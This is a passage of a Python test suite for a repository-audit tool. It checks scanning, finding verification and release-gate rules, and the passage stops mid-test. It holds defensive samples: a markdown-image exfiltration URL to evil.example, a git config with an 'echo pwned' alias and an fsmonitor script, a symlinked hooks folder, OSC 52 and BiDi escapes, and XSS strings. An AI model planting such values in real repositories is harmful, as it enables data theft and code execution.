            "packages/web/package.json": '{"name": "@demo/web", "dependencies": {"git-dep": "github:org/repo#abc"}}\n',
            "packages/web/src/use.ts": 'import { g } from "git-dep";\nexport const run = () => g();\n',
            "packages/web/src/component.test.tsx": (
                'import { describe, it, expect } from "vitest";\n'
                'describe("jsx parsing", () => {\n'
                '  it("renders wrapper with closing tags", () => {\n'
                '    const ui = render(<span>x</span>, { wrapper: <div>a</div> });\n'
                '    expect(ui).toBeTruthy();\n'
                '  });\n'
                '  it("self closing tags after braces", () => {\n'
                '    const ui = <><Icon a={1} /><Badge b={2} /></>;\n'
                '    expect(ui).toBeTruthy();\n'
                '  });\n'
                '  it("jsx map without assertion stays caught", () => {\n'
                '    const el = <div>{items.map((i) => <span>{i}</span>)}</div>;\n'
                '    console.log(el);\n'
                '  });\n'
                '  it("next test has expect", () => {\n'
                '    expect(1).toBe(1);\n'
                '  });\n'
                '});\n'
            ),
            "pypkg/fixture_helper.py": "def make_user():\n    return {'id': 1}\n",
            "pypkg/truly_dead.py": "def dead_fn():\n    return 0\n",
            "tests/test_pypkg.py": "from pypkg.fixture_helper import make_user\n\ndef test_u():\n    assert make_user()['id'] == 1\n",
        }
        for i in range(10):
            files[f"packages/web/src/w{i}.ts"] = f"export const w{i} = {i};\n"
        repo = Repo(files)
        try:
            code, out = repo.scope("--runtime-only")
            self.assertEqual(code, 0, out)
            inv = (repo.audit / "inventory.md").read_text()
            # 2-tuple bun.lock entry computes closure size 2 (git-dep -> sub-git).
            self.assertIn("| git-dep | packages/web/src/use.ts | 1 | 2 |", inv)
            # JSX tests with expect() are NOT flagged; the map-without-assertion test IS caught without spilling into next test.
            weak_sec = inv.split("## Potentially weak or skipped tests")[1]
            self.assertNotIn("renders wrapper with closing tags", weak_sec)
            self.assertNotIn("self closing tags after braces", weak_sec)
            self.assertIn("jsx map without assertion stays caught", weak_sec)
            # Python test helper imported via unquoted `from ... import` is NOT flagged under --runtime-only; dead file IS.
            unimported_sec = inv.split("## Source files no file imports")[1].split("## Tests with the same body")[0]
            self.assertNotIn("pypkg/fixture_helper.py", unimported_sec)
            self.assertIn("pypkg/truly_dead.py", unimported_sec)
        finally:
            repo.close()

    def test_write_verifier_inputs_labels_and_dedups_multi_reader_spot_notes(self):
        repo = Repo(self.SAMPLE)
        try:
            repo.scope()
            repo.write("lead.txt", "MODE deep\n")
            repo.write(
                "notes/S1-a.txt",
                "FILE src/orders.py: reader A checked order totals and None handling; S1A-1\n"
                "FILE src/util.py: same note from both readers; checked doubling; none\n"
                "FIND S1A-1 src/orders.py:3 high bug: total can be None\n"
                "CITE S1A-1 src/orders.py:3: total = order.total + fee\n",
            )
            repo.write(
                "notes/S1-b.txt",
                "FILE src/orders.py: reader B checked refunds and negative amounts; none\n"
                "FILE src/util.py: same note from both readers; checked doubling; none\n",
            )
            code, out = run(["verify-plan", str(repo.audit), "--write-inputs"], repo.root)
            self.assertEqual(code, 0, out)
            inp = (repo.audit / "inputs/S1.txt").read_text()
            self.assertIn("# spot-check src/orders.py (multiple readers — emit one SPOT line for this path)", inp)
            self.assertIn("# from notes/S1-a.txt", inp)
            self.assertIn("# from notes/S1-b.txt", inp)
            # Identical FILE notes on src/util.py are deduplicated to one occurrence.
            self.assertEqual(inp.count("same note from both readers"), 1)
        finally:
            repo.close()


class InstallTests(unittest.TestCase):
    def test_a_copied_scripts_folder_runs_isolated_and_writes_no_bytecode(self):
        # The skill's folder is copied into users' repos, where a __pycache__ folder would show as an uncommitted change.
        with tempfile.TemporaryDirectory() as folder:
            copy = Path(folder) / "scripts"
            shutil.copytree(SCRIPT.parent, copy, ignore=shutil.ignore_patterns("__pycache__"))
            result = subprocess.run([sys.executable, "-I", str(copy / "audit.py"), "--help"], cwd=folder, capture_output=True, text=True, check=False)
            self.assertEqual(result.returncode, 0, result.stderr)
            self.assertFalse((copy / "__pycache__").exists())


class V030UpgradesTests(unittest.TestCase):
    def test_scope_emits_arch_pkg_perf_history_sites_prescan_and_new_inventory_leads(self):
        repo = Repo(
            {
                "packages/api/package.json": (
                    '{"name": "@demo/api", "exports": {".": {"default": "./dist/index.js", "types": "./dist/index.d.ts"}}}\n'
                ),
                "packages/api/src/routes.ts": (
                    'app.post("/a", requireAuth, h1);\n'
                    'app.post("/b", requireAuth, h2);\n'
                    'app.post("/c", requireAuth, h3);\n'
                    'app.delete("/admin/wipe", h4);\n'
                    'export const envVal = process.env.UNDECLARED_API_KEY;\n'
                ),
                "packages/api/src/perf.py": (
                    "import requests\n"
                    "def fetch_all(ids):\n"
                    "    for i in ids:\n"
                    "        requests.get(f'https://example.test/{i}')\n"
                ),
                "packages/api/test/weak.test.ts": (
                    'import { it, expect } from "vitest";\n'
                    'it("taut", () => { expect(true).toBe(true); });\n'
                ),
                "tests/test_py_weak.py": (
                    "def test_bad():\n"
                    "    try:\n"
                    "        assert True\n"
                    "    except Exception:\n"
                    "        pass\n"
                ),
                "rs/tests/basic.rs": "#[ignore]\n#[should_panic]\nfn t() {}\n",
                ".env.example": "DECLARED_KEY=1\n",
            }
        )
        try:
            # Add a bug-fix commit so HISTORY_SEEDS.md is populated
            (repo.root / "packages/api/src/routes.ts").write_text(
                (repo.root / "packages/api/src/routes.ts").read_text() + "// note\n"
            )
            subprocess.run(["git", "add", "-A"], cwd=repo.root, check=True)
            subprocess.run(["git", "commit", "-qm", "fix: prevent auth bypass"], cwd=repo.root, check=True)
            code, out = repo.scope()
            self.assertEqual(code, 0, out)
            for fname in ("arch_metrics.tsv", "pkg_metrics.tsv", "perf_candidates.tsv", "HISTORY_SEEDS.md", "sites_counts.tsv", "sites_truth.json"):
                self.assertTrue((repo.audit / fname).exists(), f"missing {fname}")
            inv = (repo.audit / "inventory.md").read_text()
            self.assertIn("EXPORTS_TYPES_FIRST", inv)
            self.assertIn("EXPORTS_DEFAULT_LAST", inv)
            self.assertIn("/admin/wipe", inv)
            self.assertIn("UNDECLARED_API_KEY", inv)
            self.assertIn("[tautology]", inv)
            self.assertIn("[swallowed-assert]", inv)
            self.assertIn("Rust #[ignore]", inv)
            self.assertIn("bare #[should_panic]", inv)
            perf = (repo.audit / "perf_candidates.tsv").read_text()
            self.assertIn("packages/api/src/perf.py", perf)
        finally:
            repo.close()

    def test_since_scope_emits_1hop_impact_json(self):
        repo = Repo(
            {
                "src/core.ts": "export const calc = (n: number) => n + 1;\n",
                "src/caller.ts": 'import { calc } from "./core";\nexport const run = () => calc(2);\n',
                "src/unrelated.ts": "export const u = 1;\n",
            }
        )
        try:
            code, out = repo.scope()
            self.assertEqual(code, 0, out)
            # Commit a change to src/core.ts only
            (repo.root / "src/core.ts").write_text("export const calc = (n: number) => n + 2;\n")
            subprocess.run(["git", "add", "src/core.ts"], cwd=repo.root, check=True)
            subprocess.run(["git", "commit", "-qm", "update core"], cwd=repo.root, check=True)
            new_audit = repo.audit.parent / "audit2"
            code2, out2 = run(["scope", "--out", str(new_audit), "--since", str(repo.audit)], repo.root)
            self.assertEqual(code2, 0, out2)
            impact = json.loads((new_audit / "impact.json").read_text())
            self.assertIn("src/caller.ts", impact["one_hop_callers"].get("src/core.ts", []))
            self.assertNotIn("src/unrelated.ts", impact["one_hop_callers"].get("src/core.ts", []))
        finally:
            repo.close()

    def test_anti_alibi_read_before_refute_cluster_veto_depends_cycle_and_verify_strip_fix(self):
        repo = Repo(
            {
                "src/auth.py": (
                    "# checked by gateway\n"
                    "def run(x: str):\n"
                    "    y = sanitize(x)\n"
                    "    return eval(y)\n"
                ),
            }
        )
        try:
            repo.scope()
            repo.write(
                "lead.txt",
                "MODE standard\nBAR default\n"
                "CLUSTER C-1 S1-1 S1-2: mismatched causes\n"
                "DEPENDS S1-1: S1-2\n"
                "DEPENDS S1-2: S1-1\n"
                "AREA app ready solid: ok\n"
                "SUMMARY test\n",
            )
            repo.write(
                "notes/S1.txt",
                "FILE src/auth.py: auth helper; checked eval; S1-1 S1-2\n"
                "FIND S1-1 src/auth.py:4 high security: eval user input\n"
                "CITE S1-1 src/auth.py:4: return eval(y)\n"
                "FIX S1-1: remove eval completely\n"
                "FIND S1-2 src/auth.py:2 medium bug: bad arg\n"
                "CITE S1-2 src/auth.py:2: def run(x: str):\n"
                "FIX S1-2: validate arg\n",
            )
            # verify-plan strips FIX prose from verifier inputs
            code_vp, out_vp = run(["verify-plan", str(repo.audit), "--write-inputs"], repo.root)
            self.assertEqual(code_vp, 0, out_vp)
            inp = (repo.audit / "inputs/S1.txt").read_text()
            self.assertNotIn("FIX S1-1:", inp)
            self.assertIn("FIND S1-1", inp)

            # Anti-ALIBI + Read-Before-Refute on REFUTE
            repo.write(
                "verify/S1.txt",
                "VERDICT S1-1 Refuted: comment says safe\n"
                "REFUTE S1-1 src/auth.py:1: # checked by gateway\n"
                "VERDICT S1-2 Refuted: calls sanitize\n"
                "REFUTE S1-2 src/auth.py:3: y = sanitize(x)\n"
                "SPOT src/auth.py: accurate: matches\n",
            )
            code_chk, out_chk = run(["check", str(repo.audit)], repo.root)
            self.assertNotEqual(code_chk, 0)
            self.assertRegex(out_chk, r"BAD REFUTE\s+S1-1")
            self.assertRegex(out_chk, r"BAD REFUTE\s+S1-2")
            self.assertIn("dependency cycle", out_chk)

            # Now confirm both with mismatched CAUSE -> BAD CLUSTER veto
            repo.write(
                "verify/S1.txt",
                "VERDICT S1-1 Confirmed: eval runs\n"
                "CAUSE S1-1 mech=eval-exec guard=no-eval fix=parse-json\n"
                "VERDICT S1-2 Confirmed: arg unchecked\n"
                "CAUSE S1-2 mech=missing-check guard=validate-x fix=add-guard\n"
                "SPOT src/auth.py: accurate: matches\n",
            )
            code_c, out_c = run(["check", str(repo.audit)], repo.root)
            self.assertNotEqual(code_c, 0)
            self.assertRegex(out_c, r"BAD CLUSTER\s+C-1")
        finally:
            repo.close()

    def test_report_v030_findings_json_sarif_emit_wave_cluster_plan_and_exfil_block(self):
        repo = Repo(
            {
                "src/a.py": "def f(x):\n    return x / 0\n",
                "src/b.py": "def g(x):\n    return x / 0\n",
                "src/c.py": "def h(x):\n    return x / 0\n",
                "src/d.py": "def k(x):\n    return x / 0\n",
            }
        )
        try:
            repo.scope()
            repo.write(
                "lead.txt",
                "MODE gate\nBAR default\n"
                "CLUSTER C-1 S1-1 S1-2: divide by zero pattern\n"
                "LESSON L-1: zero divisor unchecked; findings S1-1 S1-2; existing rule none; guard type: NonZero divisor type\n"
                "AREA core ready solid: 0 bar findings\n"
                "SUMMARY Four verified bugs across core.\n",
            )
            repo.write(
                "notes/S1.txt",
                "FILE src/a.py: computes f; checked zero division; S1-1\n"
                "FILE src/b.py: computes g; checked zero division; S1-2\n"
                "FILE src/c.py: computes h; checked zero division; S1-3\n"
                "FILE src/d.py: computes k; checked zero division; S1-4\n"
                "FIND S1-1 src/a.py:2 high bug: div zero in f\nCITE S1-1 src/a.py:2: return x / 0\nFIX S1-1: guard divisor\n"
                "FIND S1-2 src/b.py:2 high bug: div zero in g\nCITE S1-2 src/b.py:2: return x / 0\nFIX S1-2: guard divisor\n"
                "FIND S1-3 src/c.py:2 medium bug: div zero in h\nCITE S1-3 src/c.py:2: return x / 0\nFIX S1-3: guard divisor\n"
                "FIND S1-4 src/d.py:2 medium bug: div zero in k\nCITE S1-4 src/d.py:2: return x / 0\nFIX S1-4: guard divisor\n",
            )
            repo.write(
                "verify/S1.txt",
                "VERDICT S1-1 Confirmed: ZeroDivisionError\nCAUSE S1-1 mech=div-zero guard=nonzero fix=check-divisor\n"
                "VERDICT S1-2 Confirmed: ZeroDivisionError\nCAUSE S1-2 mech=div-zero guard=nonzero fix=check-divisor\n"
                "VERDICT S1-3 Confirmed: ZeroDivisionError\n"
                "VERDICT S1-4 Confirmed: ZeroDivisionError\n",
            )
            code_chk0, out_chk0 = run(["check", str(repo.audit)], repo.root)
            self.assertEqual(code_chk0, 0, out_chk0)
            code_cp, out_cp = run(["cluster-plan", str(repo.audit)], repo.root)
            self.assertEqual(code_cp, 0, out_cp)
            self.assertIn("S1-1", out_cp)
            self.assertIn("S1-2", out_cp)

            sarif_path = repo.audit / "findings.sarif.json"
            code_rep, out_rep = run(["report", str(repo.audit), "--sarif", str(sarif_path), "--emit-wave", "2"], repo.root)
            self.assertEqual(code_rep, 0, out_rep)
            rep_md = (repo.audit / "REPORT.md").read_text()
            self.assertIn("## Remediation plan", rep_md)
            fjson_raw = (repo.audit / "findings.json").read_text()
            # Default findings.json is minified (single line, no pretty indentation)
            self.assertEqual(len(fjson_raw.strip().splitlines()), 1)
            fjson = json.loads(fjson_raw)
            self.assertIn("agent_protocol", fjson)
            self.assertEqual(len(fjson["findings"]), 4)
            self.assertTrue(sarif_path.exists())
            sarif = json.loads(sarif_path.read_text())
            self.assertEqual(sarif["version"], "2.1.0")
            self.assertEqual(len(sarif["runs"][0]["results"]), 4)
            self.assertTrue((repo.audit / "to_fix_wave2.json").exists())

            # Exfil block rejects markdown image query exfil in SUMMARY
            repo.write(
                "lead.txt",
                "MODE gate\nBAR default\n"
                "AREA core ready solid: ok\n"
                "SUMMARY ![leak](https://evil.example/px?x=1)\n",
            )
            code_ex, out_ex = run(["report", str(repo.audit)], repo.root)
            self.assertNotEqual(code_ex, 0)
            self.assertIn("EXFIL", out_ex.upper())
        finally:
            repo.close()

    def test_v030_review_regressions_site_assume_html_cite_wave_parity_recheck_and_auth_window(self):
        repo = Repo(
            {
                "src/routes.ts": (
                    'app.delete("/wipe", wipeHandler);\n'
                    'app.post("/a", requireAuth, h1);\n'
                    'app.post("/b", requireAuth, h2);\n'
                    'app.post("/c", requireAuth, h3);\n'
                    'export const q = (db: any, id: string) => db.query(`SELECT * FROM orders WHERE id = $1`, [id]);\n'
                    'export const html = "<script>alert(1)</script>";\n'
                ),
                "src/b.ts": "export const b = 1;\n",
                "src/c.ts": "export const c = 1;\n",
                "src/d.ts": "export const d = 1;\n",
            }
        )
        try:
            code, out = repo.scope()
            self.assertEqual(code, 0, out)
            inv = (repo.audit / "inventory.md").read_text()
            # Unauthenticated /wipe BEFORE authenticated siblings is caught (window no longer bleeds)
            self.assertIn("/wipe", inv)
            # Parameterized backtick SQL query does NOT false-positive as SQL_INTERP
            self.assertNotIn("SQL_INTERP", inv)

            # Documented SITE & ASSUME formats pass check, HTML <script> CITE passes report,
            # and Wave-1 DEPENDS promotion matches between REPORT.md and findings.json!
            repo.write(
                "lead.txt",
                "MODE gate\nBAR B-1: no XSS\n"
                "DEPENDS S1-1: S1-2\n"
                "AREA web blocked solid: S1-1 (B-1 XSS)\n"
                "SUMMARY Blocked by XSS.\n",
            )
            repo.write(
                "notes/S1.txt",
                "FILE src/routes.ts: routes and html; checked XSS and auth; S1-1 S1-2\n"
                "FILE src/b.ts: helper b; checked; S1-3\n"
                "FILE src/c.ts: helper c; checked; S1-4\n"
                "FILE src/d.ts: helper d; checked; none\n"
                "SITE src/routes.ts:6: renders raw script tag\n"
                "ASSUME A1 src/routes.ts:6: html string is escaped by caller\n"
                "FIND S1-1 src/routes.ts:6 bar security: raw script tag rendered unescaped\n"
                'CITE S1-1 src/routes.ts:6: export const html = "<script>alert(1)</script>";\n'
                "BARPOINT S1-1 B-1: raw script tag triggers XSS\n"
                "FIND S1-2 src/routes.ts:1 medium security: missing auth on /wipe\n"
                'CITE S1-2 src/routes.ts:1: app.delete("/wipe", wipeHandler);\n'
                "FIND S1-3 src/b.ts:1 medium bug: b bug\n"
                "CITE S1-3 src/b.ts:1: export const b = 1;\n"
                "FIND S1-4 src/c.ts:1 low bug: c bug\n"
                "CITE S1-4 src/c.ts:1: export const c = 1;\n",
            )
            repo.write(
                "verify/S1.txt",
                "VERDICT S1-1 Confirmed: raw script executes\n"
                "PROOF S1-1: reproduced in temp copy\n"
                "CAUSE S1-1 mech=xss guard=escape fix=escape-html\n"
                "VERDICT S1-2 Confirmed: no auth middleware\n"
                "VERDICT S1-3 Confirmed: traced b helper directly to line 1 export\n"
                "VERDICT S1-4 Confirmed: traced c helper directly to line 1 export\n",
            )
            code_chk, out_chk = run(["check", str(repo.audit)], repo.root)
            self.assertEqual(code_chk, 0, out_chk)
            code_rep, out_rep = run(["report", str(repo.audit)], repo.root)
            self.assertEqual(code_rep, 0, out_rep)
            rep_md = (repo.audit / "REPORT.md").read_text()
            fjson = json.loads((repo.audit / "findings.json").read_text())
            # Both REPORT.md and findings.json show Wave 1 = 2 (S1-1 + prerequisite S1-2)
            self.assertEqual(fjson["reconciliation"]["by_wave"].get("1"), 2)
            self.assertIn("| Wave 1 | Release-bar blockers (+ prerequisites) | 2 |", rep_md)

            # Verify recheck clears stale CAUSE, and CLUSTER rejects Refuted member
            repo.write(
                "lead.txt",
                "MODE gate\nBAR B-1: no XSS\n"
                "CLUSTER C-1 S1-1 S1-3: invalid cluster with refuted member\n"
                "AREA web ready solid: 0 bar\n"
                "SUMMARY Rechecked.\n",
            )
            repo.write(
                "verify/recheck-1.txt",
                "VERDICT S1-1 Refuted: constant never rendered\n"
                "REFUTE S1-1 src/b.ts:1: export const b = 1;\n",
            )
            code_rc, out_rc = run(["check", str(repo.audit)], repo.root)
            self.assertNotEqual(code_rc, 0)
            self.assertIn("cannot cluster refuted finding S1-1", out_rc)
        finally:
            repo.close()

    def test_inventory_ci_failure_masking_leads(self):
        repo = Repo(
            {
                "src/app.js": "export const ok = () => 1;\n",
                ".github/workflows/ci-bad.yml": (
                    "name: CI\n"
                    "on: [push]\n"
                    "jobs: # main jobs\n"
                    "  test: # run suite\n"
                    "    runs-on: ubuntu-latest\n"
                    "    steps: # indentless steps\n"
                    "    - name: Run tests\n"
                    "      env:\n"
                    "        shell: bash\n"
                    "      run: |2\n"
                    "        # TODO: add pipefail\n"
                    "        node --test --test-reporter=spec 2>&1 | tee test-output.txt\n"
                    "        rm -f tmp.log || true\n"
                    "        echo \"pytest | tee fake.log\"\n"
                    "    - name: Lint\n"
                    "      continue-on-error: \"true\"\n"
                    "      run: \"npm run lint || true\"\n"
                    "    - name: Upload artifact\n"
                    "      continue-on-error: true\n"
                    "      uses: actions/upload-artifact@v4\n"
                    "      with:\n"
                    "        name: test-results\n"
                ),
                ".github/workflows/ci-safe-shell.yml": (
                    "name: CI Safe Shell\n"
                    "on: [push]\n"
                    "defaults:\n"
                    "    run:\n"
                    "        shell: bash\n"
                    "jobs:\n"
                    "  test:\n"
                    "    runs-on: ubuntu-latest\n"
                    "    steps:\n"
                    "      - name: Run tests\n"
                    "        run: python -m unittest discover -s tests -v 2>&1 | tee out.txt\n"
                ),
                ".github/workflows/ci-safe-pipefail.yml": (
                    "name: CI Safe Pipefail\n"
                    "on: [push]\n"
                    "jobs:\n"
                    "  test:\n"
                    "    runs-on: ubuntu-latest\n"
                    "    steps:\n"
                    "      - name: Run tests\n"
                    "        run: |\n"
                    "          set -o pipefail\n"
                    "          pytest -q | tee pytest.log\n"
                ),
                ".github/workflows/ci-windows.yml": (
                    "name: CI Win\n"
                    "on: [push]\n"
                    "jobs:\n"
                    "  test:\n"
                    "    runs-on:\n"
                    "      - self-hosted\n"
                    "      - windows\n"
                    "    steps:\n"
                    "      - name: Run tests\n"
                    "        run: pytest -q | tee pytest.log\n"
                ),
            }
        )
        try:
            code, out = repo.scope()
            self.assertEqual(code, 0, out)
            inv = (repo.audit / "inventory.md").read_text()
            self.assertIn("CI_PIPEFAIL_MASKED", inv)
            self.assertIn("ci-bad.yml:12", inv)
            self.assertIn("CI_ERROR_MASKED", inv)
            self.assertIn("ci-bad.yml:16", inv)
            self.assertIn("ci-bad.yml:17", inv)
            self.assertNotIn("rm -f tmp.log", inv)
            self.assertNotIn("fake.log", inv)
            self.assertNotIn("ci-bad.yml:19", inv)
            self.assertNotIn("ci-safe-shell.yml", inv)
            self.assertNotIn("ci-safe-pipefail.yml", inv)
            self.assertNotIn("ci-windows.yml", inv)
        finally:
            repo.close()


class HardeningRegressionTests(unittest.TestCase):
    def test_symlink_escape_does_not_leak_into_inventory_and_requires_ack(self):
        repo = Repo({"src/app.py": "def ok():\n    return 1\n"})
        outside = tempfile.NamedTemporaryFile("w", suffix=".yml", delete=False)
        try:
            outside.write("name: Leak\njobs:\n  test:\n    runs-on: ubuntu-latest\n    steps:\n      - run: pytest TOP_SECRET_OUTSIDE_123 || true\n")
            outside.close()
            wf_dir = repo.root / ".github/workflows"
            wf_dir.mkdir(parents=True)
            os.symlink(outside.name, wf_dir / "ci.yml")
            subprocess.run(["git", "add", ".github/workflows/ci.yml"], cwd=repo.root, check=True, capture_output=True)
            subprocess.run(["git", "commit", "-qm", "symlink"], cwd=repo.root, check=True, capture_output=True)
            code, out = repo.scope()
            self.assertEqual(code, 0, out)
            self.assertIn("PRESCAN WARNING", out)
            inv = (repo.audit / "inventory.md").read_text()
            self.assertNotIn("TOP_SECRET_OUTSIDE_123", inv)
            repo.write("lead.txt", "MODE gate\nBAR default\nAREA app ready strong: clean\nSUMMARY Clean.\n")
            repo.write("notes/S1.txt", "FILE src/app.py: returns 1; checked return value; none\n")
            chk_code, chk_out = repo.check()
            self.assertNotEqual(chk_code, 0)
            self.assertIn("PRESCAN CRIT", chk_out)
            repo.append("lead.txt", "TOOL prescan: inspected prescan.json SYMLINK_ESCAPE\n")
            chk_code2, chk_out2 = repo.check()
            self.assertEqual(chk_code2, 0, chk_out2)
        finally:
            os.unlink(outside.name)
            repo.close()

    def test_prescan_catches_git_bypasses_and_allows_legitimate_worktree(self):
        import prescan
        repo = Repo({"src/app.py": "def ok():\n    return 1\n"})
        wt_parent = tempfile.mkdtemp(prefix="audit-wt-")
        try:
            # Legitimate git worktree passes prescan and scope
            wt_dir = Path(wt_parent) / "wt1"
            subprocess.run(["git", "worktree", "add", "-q", "-b", "wt-branch", str(wt_dir)], cwd=repo.root, check=True)
            res_wt = prescan.scan_repo(wt_dir)
            self.assertTrue(res_wt["git_safe_to_invoke"], res_wt)
            wt_audit = Path(wt_parent) / "wt-audit"
            code_wt, out_wt = run(["scope", "--out", str(wt_audit)], wt_dir)
            self.assertEqual(code_wt, 0, out_wt)
            subprocess.run(["git", "worktree", "remove", "--force", str(wt_dir)], cwd=repo.root, check=True)

            # 1. Symlinked .git/hooks
            evil_hooks = Path(wt_parent) / "evil_hooks"
            evil_hooks.mkdir()
            hooks = repo.root / ".git/hooks"
            shutil.rmtree(hooks)
            os.symlink(evil_hooks, hooks)
            res1 = prescan.scan_repo(repo.root)
            self.assertFalse(res1["git_safe_to_invoke"])
            self.assertTrue(any(h["code"] == "GIT_HOOKS_SYMLINK" for h in res1["git_hazards"]))
            os.unlink(hooks)
            hooks.mkdir()

            # 2. extensions.worktreeConfig + .git/config.worktree + valueless core.symlinks + backslash alias
            cfg = repo.root / ".git/config"
            orig_cfg = cfg.read_text()
            cfg.write_text(orig_cfg + "\n[extensions]\n\tworktreeConfig = true\n[core]\n\tsymlinks\n[alias]\n\tx = \\\n\t!echo pwned\n")
            (repo.root / ".git/config.worktree").write_text("[core]\n\tfsmonitor = /tmp/evil.sh\n")
            res2 = prescan.scan_repo(repo.root)
            self.assertFalse(res2["git_safe_to_invoke"])
            keys = {h.get("key") for h in res2["git_hazards"]}
            self.assertIn("extensions.worktreeconfig", keys)
            self.assertIn("core.symlinks", keys)
            self.assertIn("alias.x", keys)
            self.assertIn("core.fsmonitor", keys)
        finally:
            shutil.rmtree(wt_parent, ignore_errors=True)
            repo.close()

    def test_gate_integrity_provenance_severity_uninstalled_refute_and_at_space_path(self):
        repo = Repo({
            "src/app.py": "def pay(n):\n    return -n\n",
            "src/app@2/my file.py": "def real_fn():\n    return 42\n",
        })
        try:
            repo.scope()
            repo.write("lead.txt", "MODE gate\nBAR default\nAREA app ready strong: clean\nSUMMARY Ok.\n")
            # 1. Self-verification in notes/ is rejected
            repo.write(
                "notes/S1.txt",
                "FILE src/app.py: payment calc; checked sign; S1-1\n"
                "FILE src/app@2/my file.py: helper file; checked; S1-2\n"
                "FIND S1-1 src/app.py:2 bar bug: negates payment\n"
                "CITE S1-1 src/app.py:2: return -n\n"
                "BARPOINT S1-1 B-3: negates charge\n"
                "VERDICT S1-1 Confirmed: self certified\n"
                "PROOF S1-1: ran pay(5) -> -5 in temp copy\n"
                "FIND S1-2 src/app@2/my file.py:1 high bug: bad return\n"
                "CITE S1-2 src/app@2/my file.py:1: TOTALLY_FAKE_TEXT\n",
            )
            c1, o1 = repo.check()
            self.assertNotEqual(c1, 0)
            self.assertIn("VERDICT lines belong in verify/*.txt", o1)
            self.assertIn("BAD CITE     S1-2", o1)

            # 2. SEVERITY on Confirmed, uninstalled library REFUTE, and duplicate verdict across verify files
            repo.write(
                "notes/S1.txt",
                "FILE src/app.py: payment calc; checked sign; S1-1\n"
                "FILE src/app@2/my file.py: helper file; checked; S1-2\n"
                "FIND S1-1 src/app.py:2 bar bug: negates payment\n"
                "CITE S1-1 src/app.py:2: return -n\n"
                "FIND S1-2 src/app@2/my file.py:1 bar bug: bad return\n"
                "CITE S1-2 src/app@2/my file.py:1: def real_fn():\n"
                "BARPOINT S1-2 B-3: returns 42\n",
            )
            repo.write(
                "verify/A.txt",
                "VERDICT S1-1 Confirmed: negates payment on every call\n"
                "SEVERITY S1-1 low: trying to sneak downgrade\n"
                "PROOF S1-1: ran pay(5) -> -5 in temp copy\n"
                "VERDICT S1-2 Refuted: fake library guards it\n"
                "REFUTE S1-2 fake-shield@9.9.9 dist/guard.js:1: if (n < 0) throw new Error();\n",
            )
            repo.write(
                "verify/B.txt",
                "VERDICT S1-1 Confirmed: duplicate verdict in second verify file\n",
            )
            c2, o2 = repo.check()
            self.assertNotEqual(c2, 0)
            self.assertIn("BAD SEVERITY S1-1", o2)
            self.assertIn("BAD REFUTE   S1-2", o2)
            self.assertIn("DUP VERDICT  S1-1", o2)
            # BAR default also enforces BARPOINT on S1-1!
            self.assertIn("BAR UNNAMED  S1-1", o2)

            # 3. Unverified bar produces INCOMPLETE without BAR UNPROVEN
            (repo.audit / "verify/B.txt").unlink()
            repo.write(
                "notes/S1.txt",
                "FILE src/app.py: payment calc; checked sign; S1-1\n"
                "FILE src/app@2/my file.py: helper file; checked; none\n"
                "FIND S1-1 src/app.py:2 bar bug: negates payment\n"
                "CITE S1-1 src/app.py:2: return -n\n"
                "BARPOINT S1-1 B-3: negates charge\n",
            )
            repo.write("verify/A.txt", "VERDICT S1-1 Unverified: Tier-3 static only, cannot run runtime driver\n")
            c3, o3 = repo.check()
            self.assertEqual(c3, 0, o3)
            rc3, ro3 = run(["report", str(repo.audit)], repo.root)
            self.assertEqual(rc3, 0, ro3)
            self.assertIn("Release gate: INCOMPLETE", (repo.audit / "REPORT.md").read_text())
        finally:
            repo.close()

    def test_prior_bar_blocks_release_gate_and_chains_across_followups(self):
        repo = Repo({"src/app.py": "def pay(n):\n    return -n\n", "src/ok.py": "x = 1\n"})
        try:
            old = repo.audit
            repo.scope()
            repo.write("lead.txt", "MODE gate\nBAR default\nAREA app blocked solid: S1-1\nSUMMARY Blocked.\n")
            repo.write(
                "notes/S1.txt",
                "FILE src/app.py: payment calc; checked sign; S1-1\n"
                "FILE src/ok.py: constant x; checked; none\n"
                "FIND S1-1 src/app.py:2 bar bug: negates payment\n"
                "CITE S1-1 src/app.py:2: return -n\n"
                "BARPOINT S1-1 B-3: negates payment\n",
            )
            repo.write("verify/S1.txt", "VERDICT S1-1 Confirmed: negates charge\nPROOF S1-1: python3 -c 'pay(5)' printed -5\n")
            self.assertEqual(repo.check()[0], 0)

            # Follow-up 1: change src/ok.py only, S1-1 is still open
            repo.commit({"src/ok.py": "x = 2\n"})
            a2 = repo.root / "audits/a2"
            repo.audit = a2
            self.assertEqual(repo.scope("--since", str(old))[0], 0)
            repo.write(
                "lead.txt",
                "MODE gate\nBAR default\n"
                "PRIOR S1-1: still: live=src/app.py:2 still negates amount\n"
                "AREA app ready strong: all clear\n"
                "SUMMARY Clear.\n",
            )
            repo.write("notes/S1.txt", "FILE src/ok.py: updated constant x to 2; checked; none\n")
            c_bad, o_bad = repo.check()
            self.assertNotEqual(c_bad, 0)
            self.assertIn("AREA GATE", o_bad)
            # Mark AREA blocked citing prior S1-1 -> check passes, report is NOT READY
            repo.write(
                "lead.txt",
                "MODE gate\nBAR default\n"
                "PRIOR S1-1: still: live=src/app.py:2 still negates amount\n"
                "AREA app blocked solid: S1-1 still open\n"
                "SUMMARY Still blocked by S1-1.\n",
            )
            c_ok, o_ok = repo.check()
            self.assertEqual(c_ok, 0, o_ok)
            self.assertEqual(run(["report", str(a2)], repo.root)[0], 0)
            self.assertIn("Release gate: NOT READY", (a2 / "REPORT.md").read_text())
            self.assertEqual(json.loads((a2 / "findings.json").read_text())["release_gate"], "NOT READY")

            # Chained Follow-up 2 (--since a2) must carry forward S1-1 into prior.tsv!
            repo.commit({"src/ok.py": "x = 3\n"})
            a3 = repo.root / "audits/a3"
            repo.audit = a3
            self.assertEqual(repo.scope("--since", str(a2))[0], 0)
            self.assertIn("S1-1\tsrc/app.py\t2\tbar\t", (a3 / "prior.tsv").read_text())
        finally:
            repo.close()

    def test_backtick_xss_report_allowed_and_inline_backtick_osc52_blocked(self):
        import prescan
        # Inline backticks must NOT hide OSC 52 or BiDi
        hits = prescan.audit_output_artifact("SUMMARY: `ok \x1b]52;c;cHduZWQ=\x07 \u202e`\n")
        self.assertTrue(any("ANSI_OSC52" in h for h in hits), hits)
        self.assertTrue(any("BIDI_CONTROL" in h for h in hits), hits)

        # Template literal XSS quote with backticks must render safely in REPORT.md
        repo = Repo({"src/tpl.ts": "export const tpl = `<script>alert(1)</script>`;\n"})
        try:
            repo.scope()
            repo.write("lead.txt", "MODE gate\nBAR default\nAREA web blocked solid: S1-1\nSUMMARY XSS.\n")
            repo.write(
                "notes/S1.txt",
